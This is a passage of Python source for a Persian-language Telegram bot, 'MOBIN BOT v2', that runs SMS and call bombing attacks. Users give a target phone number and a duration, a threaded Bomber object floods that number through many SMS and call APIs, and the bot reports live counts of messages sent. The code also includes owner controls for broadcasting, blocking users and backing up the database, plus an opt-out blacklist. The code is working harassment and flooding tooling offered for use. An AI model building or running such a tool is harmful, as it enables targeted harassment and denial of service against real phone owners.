        [btn("🔄 رفرش", "o_monitor", "primary")],
        [btn("◀️ بازگشت", "owner_panel", "danger")]]})

    elif data == "o_backup":
        if not is_owner(uid): return
        try:
            with open(DB_PATH, "rb") as f:
                bot.send_document(chat, f, caption="📥 بکاپ دیتابیس")
        except Exception as e:
            send_colored(chat, f"❌ خطا: {e}")

    elif data == "o_find":
        if not is_owner(uid): return
        user_state[uid] = {"step": "await_find"}
        edit_colored(chat, mid, "🔍 آیدی عددی یا یوزرنیم:",
                     {"inline_keyboard": [[btn("❌ لغو", "owner_panel", "danger")]]})

    elif data == "o_settings":
        if not is_owner(uid): return
        edit_colored(chat, mid, f"""
⚙️ <b>تنظیمات</b>

🌐 API: <code>{len(ALL_APIS):,}</code>
📩 SMS: <code>{len(SMS_APIS):,}</code>
📞 CALL: <code>{len(CALL_APIS):,}</code>
🎯 Threads: <code>{DEFAULT_THREADS}</code>
⏱ Max: <code>{MAX_DURATION}s</code>
👑 Owners: <code>{", ".join(map(str, OWNER_IDS))}</code>
📢 Channels: <code>{", ".join(FORCE_CHANNELS)}</code>
""", {"inline_keyboard": [[btn("◀️ بازگشت", "owner_panel", "danger")]]})

def _launch_attack(chat, mid, uid, target, mode, duration):
    if mode in ("SMS", "NUCLEAR") and db_is_blacklisted(target):
        edit_colored(chat, mid, f"""
🚫 <b>حمله مسدود شد</b>

شماره <code>{normalize_phone(target)}</code> در Blacklist است و بمبر پیامکی روی آن اجرا نمی‌شود.
""", {"inline_keyboard": [[btn("🏠 منو", "back_main", "primary")]]})
        return

    edit_colored(chat, mid, f"""
🚀 <b>حمله شروع شد!</b>

🎯 هدف: <code>{target}</code>
🎛 حالت: <b>{mode}</b>
⏱ مدت: <b>{duration}s</b>

📡 در حال ارسال...
""", {"inline_keyboard": [[btn("🛑 توقف", f"stop_{uid}", "danger")]]})

    bomber = Bomber(target, mode)
    ACTIVE_ATTACKS[uid] = bomber

    last_update = [0]
    def on_tick(sent, failed, calls, elapsed):
        now = time.time()
        if now - last_update[0] < 3: return
        last_update[0] = now
        try:
            edit_colored(chat, mid, f"""
🚀 <b>حمله در جریان</b>

🎯 هدف: <code>{target}</code>
🎛 حالت: <b>{mode}</b>
⏱ سپری: <b>{elapsed:.0f}s / {duration}s</b>

✅ ارسال موفق: <code>{sent:,}</code>
❌ ناموفق: <code>{failed:,}</code>
📞 تماس: <code>{calls:,}</code>
⚡ سرعت: <code>{sent/max(elapsed,1):.1f}/s</code>
""", {"inline_keyboard": [[btn("🛑 توقف", f"stop_{uid}", "danger")]]})
        except: pass

    def runner():
        s, f, c = bomber.run(duration, DEFAULT_THREADS, on_tick=on_tick)
        db_log_attack(uid, target, mode, duration, s, f)
        ACTIVE_ATTACKS.pop(uid, None)
        reason = "بمباران متوقف شد (Blacklist یا کاربر)" if bomber.stop_flag and s == 0 else "حمله تمام شد"
        edit_colored(chat, mid, f"""
✅ <b>{reason}</b>

🎯 هدف: <code>{target}</code>
🎛 حالت: <b>{mode}</b>
⏱ مدت: <b>{duration}s</b>

📊 <b>نتیجه:</b>
✅ موفق: <code>{s:,}</code>
❌ ناموفق: <code>{f:,}</code>
📞 تماس: <code>{c:,}</code>
⚡ میانگین: <code>{s/max(duration,1):.1f}/s</code>
""", {"inline_keyboard": [[btn("🏠 منو", "back_main", "primary")]]})

    threading.Thread(target=runner, daemon=True).start()

@bot.callback_query_handler(func=lambda c: c.data.startswith("stop_"))
def on_stop(c):
    uid = c.from_user.id
    b = ACTIVE_ATTACKS.get(uid)
    if b:
        b.stop(); answer_cb(c.id, "🛑 در حال توقف...", alert=True)
    else:
        answer_cb(c.id, "حمله‌ای فعال نیست", alert=True)

# ═══════════ TEXT HANDLER (state machine) ═══════════
@bot.message_handler(func=lambda m: True, content_types=["text"])
def on_text(m):
    uid = m.from_user.id
    db_add_user(uid, m.from_user.username or "", m.from_user.first_name or "")

    if not is_owner(uid):
        miss = missing_channels(uid)
        if miss:
            send_colored(m.chat.id, force_join_text(miss), force_join_kb(miss))
            return

    st = user_state.get(uid)
    if not st: return
    step = st.get("step")

    # ── هدف ──
    if step == "await_target":
        target = m.text.strip()
        if not (target.startswith(("0","+","9"))) or len(target) < 10:
            send_colored(m.chat.id, "❌ شماره نامعتبر. دوباره بفرست:")
            return
        st["target"] = target; st["step"] = "await_duration"
        send_colored(m.chat.id, f"🎯 هدف: <code>{target}</code>\n\n⏱ مدت (ثانیه) — بین {MIN_DURATION} و {MAX_DURATION}:",
                     {"inline_keyboard": [[btn("❌ لغو", "back_main", "danger")]]})
        return

    # ── مدت ──
    if step == "await_duration":
        try:
            dur = int(m.text.strip())
            if dur < MIN_DURATION or dur > MAX_DURATION: raise ValueError
        except:
            send_colored(m.chat.id, f"❌ عدد بین {MIN_DURATION} و {MAX_DURATION} بفرست:")
            return
        target = st["target"]; mode = st["mode"]
        del user_state[uid]
        # اگر blacklist بود همین‌جا هشدار بده
        if mode in ("SMS","NUCLEAR") and db_is_blacklisted(target):
            send_colored(m.chat.id, f"""
🚫 <b>این شماره در Blacklist است</b>

شماره <code>{normalize_phone(target)}</code> قبلاً غیرفعال شده و بمبر پیامکی روی آن اجرا نمی‌شود.
""", {"inline_keyboard": [[btn("🏠 منو", "back_main", "primary")]]})
            return
        send_colored(m.chat.id,
            f"🎯 هدف: <code>{target}</code>\n🎛 حالت: <b>{mode}</b>\n⏱ مدت: <b>{dur}s</b>\n\nآماده‌ای؟",
            confirm_kb(target, mode, dur))
        return

    # ── غیرفعال‌سازی SMS ──
    if step == "await_disable_phone":
        phone = normalize_phone(m.text.strip())
        if not phone.startswith("0") or len(phone) != 11:
            send_colored(m.chat.id, "❌ شماره باید با 0 شروع شود و 11 رقم باشد (مثل 09123456789).")
            return
        added = db_blacklist_add(phone, uid, reason="user_disable_sms")
        del user_state[uid]
        send_colored(m.chat.id, f"""
✅ <b>غیرفعال شد</b>

شماره <code>{added}</code> به <b>Blacklist</b> اضافه شد.

از این لحظه هیچ حمله SMS یا NUCLEAR روی این شماره اجرا نمی‌شود.
""", {"inline_keyboard": [[btn("🏠 منو", "back_main", "primary")]]})
        return

    # ── مالک ──
    if is_owner(uid):
        if step == "await_broadcast":
            text = m.text; del user_state[uid]
            users = db_all_users(); ok = 0
            send_colored(m.chat.id, f"📢 در حال ارسال به {len(users)} کاربر...")
            for u in users:
                try:
                    send_colored(u["id"], f"📢 <b>پیام مدیریت:</b>\n\n{text}")
                    ok += 1; time.sleep(0.05)
                except: pass
            send_colored(m.chat.id, f"✅ ارسال شد: {ok}/{len(users)}")
            return

        if step == "await_msg_uid":
            try:
                tid = int(m.text.strip()); st["to"] = tid; st["step"] = "await_msg_text"
                send_colored(m.chat.id, "✉️ متن پیام:")
            except: send_colored(m.chat.id, "❌ آیدی نامعتبر")
            return

        if step == "await_msg_text":
            tid = st["to"]; text = m.text; del user_state[uid]
            try:
                send_colored(tid, f"✉️ <b>پیام از مالک:</b>\n\n{text}")
                send_colored(m.chat.id, "✅ ارسال شد")
            except Exception as e:
                send_colored(m.chat.id, f"❌ خطا: {e}")
            return

        if step == "await_block_uid":
            try:
                tid = int(m.text.strip()); db_block(tid, True); del user_state[uid]
                send_colored(m.chat.id, f"🚫 کاربر <code>{tid}</code> بلاک شد")
            except: send_colored(m.chat.id, "❌ آیدی نامعتبر")
            return

        if step == "await_unblock_uid":
            try:
                tid = int(m.text.strip()); db_block(tid, False); del user_state[uid]
                send_colored(m.chat.id, f"✅ کاربر <code>{tid}</code> آنبلاک شد")
            except: send_colored(m.chat.id, "❌ آیدی نامعتبر")
            return

        if step == "await_find":
            q = m.text.strip().lstrip("@"); del user_state[uid]
            users = db_all_users()
            found = [u for u in users if str(u["id"]) == q or (u["username"] and u["username"].lower() == q.lower())]
            if not found: send_colored(m.chat.id, "❌ پیدا نشد"); return
            for u in found[:5]:
                b = "🚫 بلاک" if u["is_blocked"] else "✅ فعال"
                send_colored(m.chat.id, f"""
👤 <b>{u['first_name']}</b>
🆔 <code>{u['id']}</code>
📛 @{u['username'] or '-'}
💥 حملات: {u['total_attacks']}
📩 ارسال: {u['total_sent']:,}
وضعیت: {b}
""")
            return

        # Blacklist add/remove by owner
        if step == "await_bl_add":
            phone = normalize_phone(m.text.strip()); del user_state[uid]
            if not phone.startswith("0") or len(phone) != 11:
                send_colored(m.chat.id, "❌ شماره نامعتبر."); return
            p = db_blacklist_add(phone, uid, reason="owner_add")
            send_colored(m.chat.id, f"✅ <code>{p}</code> به Blacklist اضافه شد.")
            return

        if step == "await_bl_remove":
            phone = normalize_phone(m.text.strip()); del user_state[uid]
            ok = db_blacklist_remove(phone)
            if ok: send_colored(m.chat.id, f"✅ <code>{phone}</code> از Blacklist حذف شد.")
            else:  send_colored(m.chat.id, "❌ این شماره در Blacklist نبود.")
            return

# ═══════════ MAIN ═══════════
def main():
    print("="*60)
    print("😉✅️  MOBIN BOT v2 — RUNNING")
    print(f"👑 Owners: {OWNER_IDS}")
    print("📢 Force Channels: []")
    print(f"🌐 APIs: {len(ALL_APIS):,}")
    print("="*60)
    while True:
        try:
            bot.infinity_polling(timeout=30, long_polling_timeout=25)
        except Exception as e:
            print(f"[POLLING ERROR] {e}"); traceback.print_exc(); time.sleep(5)

if __name__ == "__main__":
    main()